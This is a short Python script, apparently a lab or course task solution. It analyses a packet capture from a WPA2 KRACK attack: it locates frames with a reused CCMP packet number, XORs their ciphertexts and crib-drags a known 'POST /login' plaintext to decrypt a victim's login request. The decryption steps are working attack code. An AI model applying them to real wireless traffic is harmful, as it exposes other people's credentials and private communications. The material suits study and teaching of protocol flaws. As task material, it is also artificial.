import pandas as pd
from scapy.all import rdpcap, Dot11CCMP

# Preliminary analysis to find the pair of frames with a reused PN

VICTIM_MAC = "dc:a6:32:12:e2:0b"
RETRANSMIT_FRAME = 325

df = pd.read_csv("krack.csv", sep=";")

before = df[df["frame.number"] < RETRANSMIT_FRAME]
after = df[df["frame.number"] > RETRANSMIT_FRAME]

merged = before.merge(after, on="wlan.ccmp.extiv", suffixes=("_before", "_after"))
pd.set_option("display.max_columns", None)
print(merged[["frame.number_before", "frame.len_before", "frame.number_after", "frame.len_after", "wlan.ccmp.extiv"]])

# Extraction and XOR of the two identified frames

pkts = rdpcap("capture-2_task2.pcap")
pkt_before = pkts[245 - 1]
pkt_after = pkts[422 - 1]

cipher_before = bytes(pkt_before[Dot11CCMP].data)
cipher_after = bytes(pkt_after[Dot11CCMP].data)
print("Encrypted body lengths (before, after):", len(cipher_before), len(cipher_after))

n = min(len(cipher_before), len(cipher_after))
xor_result = bytes(a ^ b for a, b in zip(cipher_before[:n], cipher_after[:n]))
print("XOR result (hex):", xor_result.hex())


def is_printable(b):
    """Return True if the byte falls in the printable ASCII range."""
    return 32 <= b <= 126


def crib_drag(crib, data):
    """Slide a known plaintext over the XORed ciphertext at every offset,
    printing the offset and the recovered bytes whenever the
    result is entirely printable."""
    for offset in range(len(data) - len(crib) + 1):
        chunk = data[offset:offset + len(crib)]
        guess = bytes(a ^ b for a, b in zip(chunk, crib))
        if all(is_printable(c) for c in guess):
            print(offset, guess)


crib_drag(b"POST /login HTTP/1.1\r\n", xor_result)

form = open("expense-form.txt", "rb").read()

shift = 48
known_before_body = form[0: len(xor_result) - shift]
after_body = bytes(a ^ b for a, b in zip(xor_result[shift:], known_before_body))
print("Decrypted login request text:")
print(after_body)